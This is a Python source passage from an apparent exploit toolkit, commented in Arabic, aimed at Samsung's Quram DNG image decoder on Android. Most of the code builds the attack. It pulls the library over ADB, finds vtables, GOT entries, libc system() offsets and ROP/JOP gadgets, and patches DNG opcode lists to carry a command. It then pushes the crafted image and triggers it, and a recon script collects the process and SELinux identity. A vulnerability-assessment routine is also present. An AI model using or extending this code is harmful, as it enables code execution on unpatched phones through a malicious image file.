        z = zipfile.ZipFile(io.BytesIO(d))
        bad = z.testzip()
        return (bad is None and bool(z.namelist())), f"bad={bad}"
    except Exception as e:
        return False, f"{type(e).__name__}: {e}"


def exploit_check(t):
    bad = verify_sets(t)
    warn = []
    if ((t.get("gadget") or {}).get("ink64")
            and (t.get("gadget") or {}).get("ink64")
            == (t.get("gadget") or {}).get("ink_data64")):
        warn.append("ink64 == ink_data64")
    span = [t.get(f"vt_{c}") for c in CLS] + [t.get("leak_base")]
    span = [v for v in span if v]
    if len(span) == 4 and (max(span) - min(span)) >= 0x10000:
        warn.append(f"vt/leak span {max(span) - min(span):#x} >= 64K")
    return bad, warn

def validate_dng(data, mode="f32", layout="spec", cmd=None, tgt=None):
    rep = {"ok": False, "issues": [], "warn": [], "stats": {}}
    ins = inspect_tiff_bytes(data)
    rep["issues"] += ins["issues"]
    first_ids = [ops[0]["id"] for ops in ins["opcodes"].values() if ops]
    if first_ids and any(i > 64 for i in first_ids):
        rep["issues"].append("قوائم Opcode بترميز little-endian — أعد generate")
    tags = {e["tag"]: e for e in ins["entries"]}
    miss = sorted(MANDATORY - set(tags))
    if miss:
        rep["issues"].append(f"missing tags {miss}")
    _, bad = check_ops(ins, mode, layout)
    rep["issues"] += bad
    if mode == "raw16":
        rep["warn"].append("raw16: paramSize = 36+2N — Quram تشترط 0x24+4N (f32)")
    ops3 = ins["opcodes"].get(T["OL3"], [])
    rep["stats"] = {"size": len(data), "entries": len(ins["entries"]),
                    "ops": sum(len(v) for v in ins["opcodes"].values()),
                    "wh": [ins["width"], ins["height"]],
                    "file_endian": ins.get("file_endian")}
    if ins["width"] and ins["height"]:
        if ins["width"] * ins["height"] * 2 >= Layout.window:
            rep["warn"].append("صورة أكبر من الفرشاة — الفرشاة داخل البافر")
        if ins["width"] * ins["height"] * 2 > 0x40:
            rep["warn"].append("بافر البكسل خارج صنف 0x40 — الفرشاة في منطقة heap أخرى")
    e1, e2 = tags.get(T["OL3X"]), tags.get(T["OL3"])
    if e1 and e2 and not e1.get("inline") and not e2.get("inline"):
        b1 = data[e1["offset"]:e1["offset"] + e1["count"]]
        b2 = data[e2["offset"]:e2["offset"] + e2["count"]]
        if b1 != b2:
            rep["issues"].append("نسختا OpcodeList3 (51022/51010) مختلفتان")
    aa = tags.get(T["ACTIVE"])
    if aa and aa.get("raw"):
        v = struct.unpack("<4I", bytes.fromhex(aa["raw"]))
        if v[2] != ins["height"] or v[3] != ins["width"]:
            rep["issues"].append(f"ActiveArea {v} لا يطابق {ins['width']}x{ins['height']}")
    for tag, name in ((T["DCO"], "DefaultCropOrigin"), (T["DCS"], "DefaultCropSize")):
        e = tags.get(tag)
        if not e or e.get("offset") is None or e["type"] != 4 or e["count"] != 2:
            continue
        if e["offset"] + 8 > len(data):
            continue
        v = struct.unpack_from("<2I", data, e["offset"])
        want = (0, 0) if tag == T["DCO"] else (ins["width"], ins["height"])
        if v != want:
            rep["issues"].append(f"{name} {v} != {want}")
    cm = tags.get(T["CM"])
    if cm and cm["type"] != 10:
        rep["issues"].append(f"ColorMatrix1 type {cm['type']} != SRATIONAL(10)")
    if ops3:
        if ops3[-1]["id"] != ID_SCALE:
            rep["issues"].append(f"last OL3 op is {ops3[-1]['id']} not SCALE")
        if ops3[0]["id"] != ID_TRIM:
            rep["issues"].append(f"first OL3 op is {ops3[0]['id']} not TRIM")
        n_unk = sum(1 for o in ops3 if o["id"] == ID_UNK)
        if n_unk and n_unk != Layout.jop_count:
            rep["issues"].append(f"jop_count {n_unk} != {Layout.jop_count}")
        if n_unk and len(ops3) >= 2 and ops3[-2]["id"] != ID_TRIM:
            rep["issues"].append("no closing TRIM before SCALE")
    if cmd is not None:
        cmd = cmd.encode() if isinstance(cmd, str) else cmd
        vw = 2 if mode == "raw16" else 4
        per = 6 * vw // 2
        maps = [o for o in ops3 if o["id"] == ID_MAP and o.get("area")]
        if ops3 and cmd and not maps:
            rep["issues"].append("cmd present but no MapTable op carries area")
        want = {}
        for j in range(0, len(cmd), 2):
            want[j] = cmd[j] | (cmd[j + 1] << 8) if j + 1 < len(cmd) else cmd[j]
        got = 0
        for j in want:
            off = Layout.cmd + j
            col, pl = off // per, (off % per) // vw
            hit = None
            for o in maps:
                a = o["area"]
                cnt = o.get("count") or 0
                if a[4] == pl and a[1] <= col < a[1] + cnt:
                    hit = o
                    break
            if hit is None:
                rep["issues"].append(f"cmd word {j} has no maptable")
                continue
            if hit.get("count") != 65536:
                rep["issues"].append(f"cmd maptable {j} count {hit.get('count')}")
            got += 1
        rep["stats"]["cmd_words"] = f"{got}/{len(want)}"
    if tgt and not tgt.get("_plain"):
        errs, warn = exploit_check(tgt)
        rep["issues"] += errs
        rep["warn"] += warn
        if tgt.get("exploit_ok") and not ops3:
            rep["issues"].append("exploit_ok but no OL3")
    if ins.get("pk_offset", -1) >= 0:
        zok, zmsg = check_zip(data[ins["pk_offset"]:])
        rep["stats"]["zip"] = zmsg
        if not zok:
            rep["issues"].append(f"zip {zmsg}")
    rep["ok"] = not rep["issues"]
    return rep["ok"], rep

def assess(dev, lib, elf, tgt=None):
    """vulnerable=True يحتاج ثلاث شواهد: تصحيح تحت الأرضية + معالج موجود
    + سلسلة جاهزة. الأرضية وحدها أو وجود المعالج وحده لا يكفيان، والتصحيح
    فوق الأرضية يعني False صريحًا لا None."""
    r = {"vulnerable": None, "reasons": [], "evidence": [],
         "handlers_located": False, "target_ready": False}
    props = (dev or {}).get("props", {})
    floor = None
    for lbl in ("ro.vendor.build.security_patch",
                "ro.build.version.security_patch"):
        v = props.get(lbl)
        if not v:
            r["reasons"].append(f"{lbl} missing")
            continue
        r["evidence"].append(f"{lbl}={v}")
        try:
            t = tuple(int(x) for x in v.split("-"))
        except ValueError:
            r["reasons"].append(f"{lbl} unparsable")
            continue
        if t < PATCH_FLOOR:
            floor = True
        elif floor is None:
            floor = False
            r["reasons"].append(f"{lbl} >= SMR Apr-2025 R1")
    if not (lib or {}).get("found"):
        r["reasons"].append("quram library not found")
        floor = None
    hits = [v for v in (elf or {}).values() if v.get("vt_DeltaPerColumn")]
    if not hits and (tgt or {}).get("vt_DeltaPerColumn"):
        hits = [tgt]
    r["handlers_located"] = bool(hits)
    r["target_ready"] = bool((tgt or {}).get("exploit_ok"))
    if not hits:
        r["reasons"].append("DeltaPerColumn handler not located")
    if not r["target_ready"]:
        r["reasons"].append("handlers located but target not validated" if hits
                            else "target not validated")
    if floor is True and hits and r["target_ready"]:
        r["vulnerable"] = True
    elif floor is True:
        r["vulnerable"] = None
        r["reasons"].append("patch below floor but chain not proven")
    elif floor is False:
        r["vulnerable"] = False
    return r


def ph_device(a):
    d = {"serial": a.serial, "props": {}, "packages": {}, "connected": False}
    rc, out, err = ADB.run("get-state")
    d["connected"] = rc == 0 and "device" in out
    if not d["connected"]:
        d["error"] = err or out
        jw("device_info.json", d)
        return 2
    for p in PROPS:
        d["props"][p] = ADB.prop(p)
    for pkg in PKGS:
        v = ADB.sh(f"dumpsys package {pkg} | grep -m1 versionName")[1].strip()
        d["packages"][pkg] = v.split("=")[-1] if v else None
    jw("device_info.json", d)
    print(f"    {d['props']['ro.product.manufacturer']} "
          f"{d['props']['ro.product.model']} sdk={d['props']['ro.build.version.sdk']}")
    return 0


def ph_discover(a):
    dev = jr("device_info.json") or {}
    abi = dev.get("props", {}).get("ro.product.cpu.abi", "arm64-v8a")
    res = {"abi": abi, "found": [], "unreadable": [], "from_apk": []}
    for name in QURAM:
        loc = WORK / name
        done = False
        for d in DIRS.get(abi, DIRS["arm64-v8a"]):
            p = f"{d}/{name}"
            if "y" not in ADB.sh(f"[ -e {p} ] && echo y")[1]:
                continue
            ok, reason = pull_remote(p, loc)
            if ok:
                h = hashlib.sha256(loc.read_bytes()).hexdigest()
                res["found"].append(dict(name=name, path=p,
                                         size=loc.stat().st_size, sha256=h))
                print(f"    [+] {p}")
                done = True
                break
            res["unreadable"].append(dict(path=p, reason=reason))
        if done:
            continue
        for pkg in PKGS:
            if pull_from_apk(pkg, name, loc):
                h = hashlib.sha256(loc.read_bytes()).hexdigest()
                res["from_apk"].append(dict(name=name, package=pkg,
                                            size=loc.stat().st_size, sha256=h))
                print(f"    [+] {pkg}!/{name}")
                break
    jw("library_info.json", res)
    return 0 if res["found"] else 2

def ph_analyze(a):
    libs = (jr("library_info.json") or {}).get("found", [])
    if not libs:
        print("    ! none")
        jw("elf_analysis.json", {})
        return 2
    libc = Path(a.libc) if a.libc else WORK / "libc.so"
    if not valid_elf(libc):
        for cand in LIBC_CAND:
            if pull_remote(cand, libc)[0]:
                print(f"    libc <- {cand}")
                break
        else:
            print("    ! libc unavailable")
    out = {}
    for l in libs:
        try:
            if elf_class(WORK / l["name"]) == 1:
                r, _ = arm_resolve(WORK / l["name"])
            else:
                r = resolve_addresses(WORK / l["name"],
                                      int(a.rtti, 0) if a.rtti else None,
                                      int(a.jump_table, 0) if a.jump_table else None,
                                      int(a.jump_base, 0) if a.jump_base else None)
        except Exception as ex:
            r = {"sets": {}, "notes": [], "confidence": None, "rtti": {},
                 "error": f"{type(ex).__name__}: {ex}"}
        out[l["name"]] = r
        print(f"    {l['name']}: conf={r.get('confidence')} "
              f"vals={len(r.get('sets') or {})}")
        for n in r.get("notes") or []:
            print(f"      note: {n}")
    jw("elf_analysis.json", out)
    best = None
    for name, r in out.items():
        st = r.get("sets") or {}
        score = len(st) + (10 if st.get("vt_DeltaPerColumn") else 0)
        if best is None or score > best[0]:
            best = (score, name, r)
    t = {"slide_pages": 16}
    if best:
        _, name, r = best
        if len(out) > 1:
            print(f"    ~ lib مختارة: {name} (بلا خلط عناوين بين مكتبتين)")
        t["lib_path"] = r.get("lib_path") or str(WORK / name)
        t = apply_sets(t, [f"{k}={v}" for k, v in (r.get("sets") or {}).items()])
    if valid_elf(libc):
        lo = libc_offsets(libc)
        if lo.get("system_delta") is not None:
            t = apply_sets(t, [f"libc.system_delta={lo['system_delta']}",
                               f"libc.sysprop_off={lo['sysprop_off']}"])
    if a.set:
        t = apply_sets(t, a.set)
    jw("target.json", t)
    print(f"    core_gaps: {t['core_gaps'] or 'none'}")
    print(f"    aux_gaps({len(t['aux_gaps'])}): {' '.join(t['aux_gaps']) or 'none'}")
    for p in t["problems"]:
        print(f"    ! {p}")
    print(f"    core_ok={t['core_ok']} exploit_ok={t['exploit_ok']}")
    if not t["core_ok"]:
        print("    -> python3 iioopp.py why -f <lib.so>")
        return 3
    return 0


def _pick_lib(a):
    if a.file:
        return a.file
    for l in (jr("library_info.json") or {}).get("found", []):
        return str(WORK / l["name"])
    return None


def ph_resolve(a):
    lib = _pick_lib(a)
    if not lib:
        print("    ! no library — run discover or -f lib.so")
        return 2
    if elf_class(lib) == 1:
        r, _ = arm_resolve(lib)
    else:
        r = resolve_addresses(lib,
                              int(a.rtti, 0) if a.rtti else None,
                              int(a.jump_table, 0) if a.jump_table else None,
                              int(a.jump_base, 0) if a.jump_base else None)
    libc = Path(a.libc) if a.libc else WORK / "libc.so"
    if valid_elf(libc):
        lo = libc_offsets(libc)
        if lo.get("system_delta") is not None:
            r["sets"]["libc.system_delta"] = lo["system_delta"]
            r["sets"]["libc.sysprop_off"] = lo["sysprop_off"]
    r["run_id"] = stamp("resolve")
    jw("resolve.json", r)
    for n in r["notes"]:
        print(f"    note: {n}")
    print("    " + " ".join(f"--set {k}={v:#x}" for k, v in sorted(r["sets"].items())))
    if a.apply:
        t = jr("target.json") or {"slide_pages": 16}
        t["lib_path"] = r["lib_path"]
        t = apply_sets(t, [f"{k}={v}" for k, v in r["sets"].items()])
        jw("target.json", t)
        print(f"    applied complete={bool(t['complete'])} "
              f"ok={bool(t['exploit_ok'])} gaps={t['gaps']} "
              f"problems={t['problems']}")
    return 0

def ph_rtti(a):
    lib = _pick_lib(a)
    if not lib:
        print("    ! no library — -f lib.so")
        return 2
    try:
        e = load_elf(lib)
    except Exception as ex:
        print(f"    ! {type(ex).__name__}: {ex}")
        return 2
    if getattr(e, "is32", False):
        print("    ! rtti للـ64 فقط — استخدم arm32")
        return 1
    found = {}
    if a.ztv:
        ti = rtti_from_ztv(e, int(a.ztv, 0))
        if ti:
            found["DeltaPerColumn"] = ti
        else:
            print(f"    ! ztv {a.ztv} لا يحمل _ZTI صالحاً")
    targets = [a.name] if a.name else list(CLS)
    for c in targets:
        if c in found:
            continue
        ti = find_rtti(e, c) or rtti_by_name(e, c)
        if ti:
            found[c] = ti
        else:
            print(f"    ! {c}: الاسم غير موجود")
    out = {"lib": lib, "lib_path": lib, "rtti": {}, "vt": {}, "sets": {}}
    for c, ti in found.items():
        vts = vtables_after(e, ti)
        out["rtti"][c] = ti
        if vts:
            out["vt"][c] = vts[0]
            out["sets"][f"vt_{c}"] = vts[0]
            print(f"    {c}: --rtti {ti:#x}  ->  vt {vts[0]:#x}")
        else:
            print(f"    {c}: --rtti {ti:#x}  ->  ! لا vtable صالح")
    tv = out["vt"].get("TrimBounds")
    if tv:
        try:
            out["sets"]["leak_base"] = e.q(tv)
        except ValueError:
            print("    ! q(vt_TrimBounds) غير مقروء")
    if out["sets"].get("vt_TrimBounds") and out["sets"].get("vt_MapTable"):
        x = out["sets"]["vt_TrimBounds"] ^ out["sets"]["vt_MapTable"]
        out["sets"]["vt_same_64k"] = int(x < 0x10000)
    jw("rtti.json", out)
    if out["sets"]:
        print("    " + " ".join(f"--set {k}={v:#x}"
                                for k, v in sorted(out["sets"].items())))
    if a.apply and out["sets"]:
        t = jr("target.json") or {"slide_pages": 16}
        t["lib_path"] = lib
        t = apply_sets(t, [f"{k}={v}" for k, v in out["sets"].items()])
        jw("target.json", t)
        print(f"    applied complete={bool(t['complete'])} "
              f"ok={bool(t['exploit_ok'])} gaps={t['gaps']} "
              f"problems={t['problems']}")
    return 0 if out["vt"] else 1


def ph_vtables(a):
    lib = _pick_lib(a)
    if not lib:
        print("    ! no library — -f lib.so")
        return 2
    try:
        e = load_elf(lib)
    except Exception as ex:
        print(f"    ! {type(ex).__name__}: {ex}")
        return 2
    if getattr(e, "is32", False):
        print("    ! vtables للـ64 فقط — استخدم arm32")
        return 1
    found = find_vtables_relaxed(e)
    if not found:
        print("    ! لا vtable لـ QuramDngOpcode* — جرّب resolve --jump-table/--jump-base")
        jw("vtables.json", {"lib": lib, "found": {}})
        return 1
    sets = {}
    for c in CLS:
        lst = found.get(c) or []
        if not lst:
            print(f"    ! {c}: لا مرشح")
            continue
        print(f"    {c}: {len(lst)} مرشح")
        for ti, vt in lst[:8]:
            print(f"      ti={ti:#x}  vt={vt:#x}")
        sets[f"vt_{c}"] = lst[0][1]
    if "vt_TrimBounds" in sets:
        try:
            sets["leak_base"] = e.q(sets["vt_TrimBounds"])
        except ValueError:
            pass
    if "vt_TrimBounds" in sets and "vt_MapTable" in sets:
        sets["vt_same_64k"] = int(
            (sets["vt_TrimBounds"] ^ sets["vt_MapTable"]) < 0x10000)
    jw("vtables.json", {"lib": lib, "found": found, "sets": sets})
    if sets:
        print("    " + " ".join(f"--set {k}={v:#x}" for k, v in sorted(sets.items())))
    if a.apply and sets:
        t = jr("target.json") or {"slide_pages": 16}
        t["lib_path"] = lib
        t = apply_sets(t, [f"{k}={v}" for k, v in sets.items()])
        jw("target.json", t)
        print(f"    applied complete={bool(t['complete'])} "
              f"ok={bool(t['exploit_ok'])} gaps={t['gaps']} "
              f"problems={t['problems']}")
    return 0 if len(sets) >= 3 else 1


def ph_arm32(a):
    lib = _pick_lib(a)
    if not lib:
        print("    ! -f lib.so (نسخة armeabi-v7a)")
        return 2
    try:
        e = Elf32(lib)
    except Exception as ex:
        print(f"    ! {type(ex).__name__}: {ex}")
        return 2
    out = {"lib": lib, "arch": "armeabi-v7a", "table": None, "opcodes": {},
           "sets": {}, "identity": lib_fingerprint(lib)}
    got = arm_dispatch(e)
    if not got:
        print("    ! لا جدول قفز ARM32 — ملف ARM64 أو مجرّد بلا نمط")
        jw("arm32.json", out)
        return 1
    base, hs = got
    out["table"] = base
    print(f"    table={base:#x} handlers={len(hs)}")
    print(f"    {'id':>3} {'class':<20} {'alloc':>6}  vtable")
    for i, va in hs.items():
        cls, alloc, names = ARM_OPCODES[i]
        vt = arm_vtable_of(e, va, names)
        out["opcodes"][i] = {"class": cls, "alloc": alloc, "handler": va, "vtable": vt}
        print(f"    {i:>3} {cls:<20} {alloc:#6x}  {vt if vt is None else hex(vt)}")
        if vt:
            out["sets"][f"arm.vt_{cls}"] = vt
            if cls in CLS:
                out["sets"][f"vt_{cls}"] = vt
    for c in CLS:
        v = out["sets"].get(f"vt_{c}")
        if v:
            try:
                out["sets"]["leak_base"] = e.q(v) & 0xFFFFFFFF
            except (ValueError, struct.error):
                pass
    jw("arm32.json", out)
    if out["sets"]:
        print("    " + " ".join(f"--set {k}={v:#x}"
                                for k, v in sorted(out["sets"].items())))
    if a.apply and out["sets"]:
        t = jr("target.json") or {"slide_pages": 16}
        t["lib_path"] = lib
        t["arch"] = "armeabi-v7a"
        t = apply_sets(t, [f"{k}={v}" for k, v in out["sets"].items()])
        jw("target.json", t)
        print(f"    applied ok={bool(t['exploit_ok'])} gaps={t['gaps']} "
              f"problems={t['problems']}")
    return 0 if "vt_DeltaPerColumn" in out["sets"] else 1


REF_LIBS = {
    "arm64": {"size": 3000448,
              "build_id": "04517117455ece8d9fcc507d18e8d21d87d6c1f5",
              "sha256": "c2af6d831cbdd819f3a9688da99dc4faa8b15d027bd29bf3dbccdc83be95e180",
              "note": "SM-A326U /system/lib64 — ملف ملخص"},
    "arm": {"size": 2765900,
            "sha256": "d6c50318979e4088a84dec7e177237026692a3c700eac11ef837ae3658324731",
            "note": "SM-A326U /system/lib — ملف ملخص"},
}


def elf_build_id(e):
    """GNU build-id من PT_NOTE (النوع 3، الاسم GNU)."""
    for off, size in e.notes:
        p, end = off, off + size
        while p + 12 <= end:
            nsz, dsz, ntype = struct.unpack_from("<III", e.raw, p)
            p += 12
            name = e.raw[p:p + nsz]
            p += (nsz + 3) & ~3
            desc = e.raw[p:p + dsz]
            p += (dsz + 3) & ~3
            if ntype == 3 and name.startswith(b"GNU"):
                return desc.hex()
    return None


def lib_fingerprint(path):
    p = Path(path)
    raw = p.read_bytes()
    fp = {"path": str(p), "size": len(raw),
          "sha256": hashlib.sha256(raw).hexdigest(),
          "arch": {2: "arm64", 1: "arm"}.get(raw[4] if len(raw) > 4 else 0, "?"),
          "build_id": None}
    try:
        fp["build_id"] = elf_build_id(load_elf(p))
    except Exception:
        pass
    return fp


def identity_verdict(fp):
    ref = REF_LIBS.get(fp.get("arch") or "")
    out = {"verdict": "unknown", "ref": ref, "diffs": []}
    if not ref:
        return out
    if fp.get("size") != ref["size"]:
        out["diffs"].append(f"size {fp.get('size')} != {ref['size']}")
    if ref.get("sha256") and fp.get("sha256") != ref["sha256"]:
        out["diffs"].append("sha256 لا يطابق المرجع")
    if ref.get("build_id"):
        if not fp.get("build_id"):
            out["diffs"].append("build_id غائب (مجرّدة؟) — تعذّر التحقق")
        elif fp["build_id"] != ref["build_id"]:
            out["diffs"].append("build_id لا يطابق المرجع")
    out["verdict"] = "mismatch" if out["diffs"] else "match"
    return out


def ph_identity(a):
    lib = _pick_lib(a)
    if not lib:
        print("    ! -f lib.so أو discover أولًا")
        return 2
    fp = lib_fingerprint(lib)
    v = identity_verdict(fp)
    t = jr("target.json") or {"slide_pages": 16}
    t["identity"] = dict(fp, verdict=v["verdict"], diffs=v["diffs"])
    if getattr(a, "allow_mismatch", False):
        t["identity_allow"] = True
    t = target_state(t)
    jw("target.json", t)
    for k in ("path", "size", "sha256", "build_id", "arch"):
        print(f"    {k:<7} {fp.get(k) if fp.get(k) is not None else '-'}")
    print(f"    verdict {v['verdict']}")
    for d_ in v["diffs"]:
        print(f"    ! {d_}")
    if v["verdict"] == "mismatch" and not t.get("identity_allow"):
        print("    -> العناوين المرجعية لم تثبت لهذه النسخة: "
              "طابق النسخة أو مرّر --allow-mismatch")
    return 0 if v["verdict"] != "mismatch" or t.get("identity_allow") else 1


def _op_offsets(d):
    """(tag, إزاحة السجل) لكل أوبكود Delta/MapTable، من مسح مستقل."""
    ins = inspect_tiff_bytes(d)
    tags = {e["tag"]: e for e in ins["entries"]}
    out = []
    for tag in OL_TAGS:
        e = tags.get(tag)
        if not e or e.get("inline"):
            continue
        off = e["offset"] + (4 if e["offset"] + 4 <= len(d) else 0)
        end = e["offset"] + e["count"]
        while off + 16 <= end:
            oid, _ver, _fl, sz = struct.unpack_from(">IIII", d, off)
            out.append((tag, off, oid, sz))
            off += 16 + sz
    return out


def ph_patch(a):
    """يعدّل plane (area[4]) وplanes (area[5]) في المكان — بلا تغيير الحجم."""
    if not a.file or not a.out:
        print("    ! -f in.dng -o out.dng")
        return 2
    if a.plane is None and a.planes is None:
        print("    ! --plane N و/أو --planes N")
        return 2
    srcp = Path(a.file)
    if not srcp.exists() and (WORK / a.file).exists():
        srcp = WORK / a.file
    if not srcp.exists():
        print(f"    ! {a.file} غير موجود (ولا في {WORK})")
        return 2
    d = bytearray(srcp.read_bytes())
    before = len(d)
    n = 0
    for tag, off, oid, sz in _op_offsets(d):
        if oid not in (ID_DELTA, ID_MAP) or sz < 36:
            continue
        if a.limit and n >= a.limit:
            break
        if a.plane is not None:
            old = struct.unpack_from(">I", d, off + 32)[0]
            struct.pack_into(">I", d, off + 32, a.plane & 0xFFFFFFFF)
            print(f"    {tag} @{off:#x}: plane {old} -> {a.plane}")
        planes = a.planes
        if planes is None and a.plane is not None:
            planes = max(a.plane - 2, 1)
        if planes is not None:
            old = struct.unpack_from(">I", d, off + 36)[0]
            struct.pack_into(">I", d, off + 36, planes & 0xFFFFFFFF)
            print(f"    {tag} @{off:#x}: planes {old} -> {planes} "
                  f"(=plane-2 ليبقى طول الشوط 1)")
        n += 1
    if not n:
        print("    ! لا أوبكود Delta/MapTable — تحقق أن -f ملف DNG صحيح")
        return 2
    Path(a.out).write_bytes(bytes(d))
    ok, rep = validate_dng(bytes(d), a.delta_encoding, a.param_layout, None,
                           jr("target.json") or {})
    print(f"    -> {a.out} {len(d)}B same_size={len(d) == before} patched={n} "
          f"valid={ok}")
    for i in rep["issues"][:8]:
        print(f"    ! {i}")
    if a.limit and n >= a.limit:
        print(f"    ~ --limit {a.limit} بلغ السقف: أوبكودات لم تُعدّل")
    if not ok:
        print("    ! كُتب الملف لكنه فاشل التحقق — rc=1")
        return 1
    return 0


def ph_run(a):
    """تشغيل DNG عبر Q: logcat يُمسح قبل التشغيل ويُقرأ بـ-d بعده فقط."""
    if not a.file:
        print("    ! -f payload.dng")
        return 2
    dex = getattr(a, "dex", None) or "/data/local/tmp/q_quram.dex"
    comp = "/data/local/tmp/quram_dng.dex"
    remote = "/sdcard/DCIM/d.dng"
    srcp = Path(a.file)
    if not srcp.exists() and (WORK / a.file).exists():
        srcp = WORK / a.file
    if not srcp.exists():
        print(f"    ! {a.file} غير موجود — نفّذ patch أولًا")
        return 2
    if ADB.run("push", str(srcp), remote)[0] != 0:
        print("    ! push فشل")
        return 2
    ADB.sh("rm -f /data/local/tmp/o.txt")
    ADB.sh("logcat -c")
    ADB.sh("logcat -b crash -c")
    time.sleep(0.5)
    cmd = (f"app_process -Djava.class.path={dex}:{comp} /system/bin Q {remote} "
           "> /data/local/tmp/o.txt 2>&1; echo EXIT=$? >> /data/local/tmp/o.txt")
    rc, _, _ = ADB.sh(cmd, timeout=90)
    time.sleep(1.5)
    out = ADB.sh("cat /data/local/tmp/o.txt")[1]
    crash = ADB.sh("logcat -b crash -d")[1]
    log = logcat_dump(400)
    qlog = logcat_dump(120, tags=("QuramDng:*", "QuramCodec:*", "QURAMDNG_N:*",
                                  "nativeloader:*"))
    blob = (out + "\n" + crash + "\n" + log + "\n" + qlog).lower()
    qlines = [l for l in (qlog + "\n" + log).splitlines()
              if "quram" in l.lower()][-20:]
    loaded = ("quram library loaded" in blob
              or any("nativeloader" in l.lower() for l in qlines))
    if "processarea" in blob:
        verdict = "sigsegv-processArea"
    elif "fatal signal" in blob or "sigsegv" in blob:
        verdict = "sigsegv-elsewhere"
    elif "error parsing opcode list" in blob or "format is invalid" in blob:
        verdict = "opcode-rejected"
    elif "stream buffer overflow" in blob:
        verdict = "opcode-overflow"
    elif not loaded:
        verdict = "quram-not-loaded"
    elif "EXIT=0" in out:
        verdict = "clean"
    else:
        verdict = "unknown"
    proven = verdict == "sigsegv-processArea"
    m = re.search(r"[Ff]ormat is invalid \(([^)]*)\)", out + crash + qlog)
    res = {"file": a.file, "dex": dex, "rc": rc, "verdict": verdict,
           "proven": proven,
           "reject_reason": m.group(1) if m else None,
           "out": out[-4000:], "crash": crash[-4000:], "ts": int(time.time()),
           "quram_loaded": loaded, "quram_lines": qlines,
           "run_id": stamp("run", {"verdict": verdict})}
    jw("run.json", res)
    print(f"    verdict={verdict} rc={rc} proven={proven}")
    if verdict == "clean":
        print("    ~ clean = خرج بلا انهيار فقط، ليس دليل استغلال")
    for l in out.strip().splitlines()[:12]:
        print(f"    | {l[:150]}")
    for l in crash.splitlines()[:12]:
        if l.strip():
            print(f"    ! {l[:150]}")
    for l in qlines[-8:]:
        print(f"    ~ {l[:150]}")
    if res["reject_reason"]:
        print(f"    ! سبب الرفض: {res['reject_reason']}")
    return 0 if verdict in ("sigsegv-processArea", "clean") else 1


PROCID_SH = """#!/system/bin/sh
D=/data/local/tmp
cat /proc/$PPID/cmdline > $D/qrecon_proc 2>/dev/null
echo >> $D/qrecon_proc
cat /proc/$PPID/attr/current >> $D/qrecon_proc 2>/dev/null
id > $D/qrecon_id 2>/dev/null
getprop ro.build.fingerprint >> $D/qrecon_id 2>/dev/null
getprop ro.build.version.security_patch >> $D/qrecon_id 2>/dev/null
cp -f $D/qrecon_id /sdcard/Download/qrecon_id 2>/dev/null
cp -f $D/qrecon_proc /sdcard/Download/qrecon_proc 2>/dev/null
echo --- id
cat $D/qrecon_id
echo --- proc
cat $D/qrecon_proc
"""


def ph_procid(a):
    """هوية العملية الأصلية وسياق SELinux (مكافئ run.sh)."""
    p = WORK / "qrecon_proc.sh"
    p.write_text(PROCID_SH)
    ADB.run("push", str(p), "/data/local/tmp/qrecon_proc.sh")
    ADB.sh("chmod 700 /data/local/tmp/qrecon_proc.sh")
    out = ADB.sh("sh /data/local/tmp/qrecon_proc.sh", timeout=20)[1]
    jw("procid.json", {"out": out, "ts": int(time.time()),
                       "run_id": stamp("procid")})
    print(out.strip()[:1200] or "    (بلا ناتج)")
    return 0 if "uid=" in out else 1


def find_gadgets(e, limit=40):
    """PIVOT: add sp,x0,#0. CALL: ldr x0,[x8,#imm] ثم br/blr x8."""
    text = e.sec(".text")
    out = {"pivot": [], "call": []}
    if not text:
        return out
    raw = e.raw
    t0 = e.va2off(text["addr"])
    t1 = t0 + text["size"]
    for o in range(t0, max(t0, t1 - 20), 4):
        w = _w(raw, o)
        if w == 0x9100001F:
            out["pivot"].append(e.off2va(o))
            continue
        if (w & 0xFFC003FF) != 0xF9400100:
            continue
        for j in range(4, 20, 4):
            n = _w(raw, o + j)
            if n in (0xD63F0100, 0xD61F0100):
                out["call"].append([e.off2va(o), j, e.off2va(o + j)])
                break
            if (n & 0xFFFFFC1F) in (0xD61F0000, 0xD63F0000) or n == 0xD65F03C0:
                break
    out["pivot"] = out["pivot"][:limit]
    out["call"] = out["call"][:limit]
    return out


def ph_gadgets(a):
    lib = _pick_lib(a) or (jr("target.json") or {}).get("lib_path")
    if not lib:
        print("    ! -f lib.so")
        return 2
    try:
        e = load_elf(lib)
    except Exception as ex:
        print(f"    ! {type(ex).__name__}: {ex}")
        return 2
    if getattr(e, "is32", False):
        print("    ! كاشف gadgets للـ64 فقط")
        return 1
    g = find_gadgets(e, getattr(a, "limit", 40) or 40)
    jw("gadgets.json", {"lib": lib, **g})
    print(f"    pivot={len(g['pivot'])} call={len(g['call'])}")
    for p in g["pivot"][:8]:
        print(f"    PIVOT {p:#x} mov sp, x0")
    for c in g["call"][:12]:
        print(f"    CALL  {c[0]:#x} ldr x0,[x8]..{c[1]}..{c[2]:#x}")
    return 0 if g["call"] else 1


def ph_offsets(a):
    t = jr("target.json") or {}
    if a.set:
        t = apply_sets(t, a.set)
        jw("target.json", t)
    g = t.get("gaps") or exploit_gaps(t)
    keys = ("vt_TrimBounds", "vt_MapTable", "vt_DeltaPerColumn", "leak_base",
            "vt_same_64k", "got.check_fp", "got.write_ihdr", "got.read_data",
            "got.sysprop", "gadget.check_ihdr", "gadget.ink64",
            "gadget.ink_data64", "gadget.read_io2", "libc.system_delta",
            "libc.sysprop_off")
    for k in keys:
        if "." in k:
            a_, b_ = k.split(".", 1)
            v = (t.get(a_) or {}).get(b_)
        else:
            v = t.get(k)
        mark = "GAP" if k in g else "OK "
        print(f"    {mark} {k:<20} {v:#x}" if isinstance(v, int)
              else f"    {mark} {k:<20} -")
    for p in (t.get("problems") or []):
        print(f"    BAD {p}")
    print(f"    state={t.get('state', '?')} complete={bool(t.get('complete'))} "
          f"exploit_ok={bool(t.get('exploit_ok'))}")
    return 0 if t.get("exploit_ok") else 1

FILL_HINT = {
    "vt_TrimBounds": "vtables --apply  (أو rtti --apply)",
    "vt_MapTable": "vtables --apply  (أو rtti --apply)",
    "vt_DeltaPerColumn": "vtables --apply  أو  resolve --jump-table X --jump-base Y --apply",
    "leak_base": "rtti --apply (بيتسجل تلقائياً مع vt)",
    "vt_same_64k": "لازم TrimBounds و MapTable في نفس صفحة 64K",
    "got.check_fp": "resolve -f lib.so --apply",
    "got.write_ihdr": "resolve -f lib.so --apply",
    "got.read_data": "resolve -f lib.so --apply",
    "got.sysprop": "resolve -f lib.so --apply",
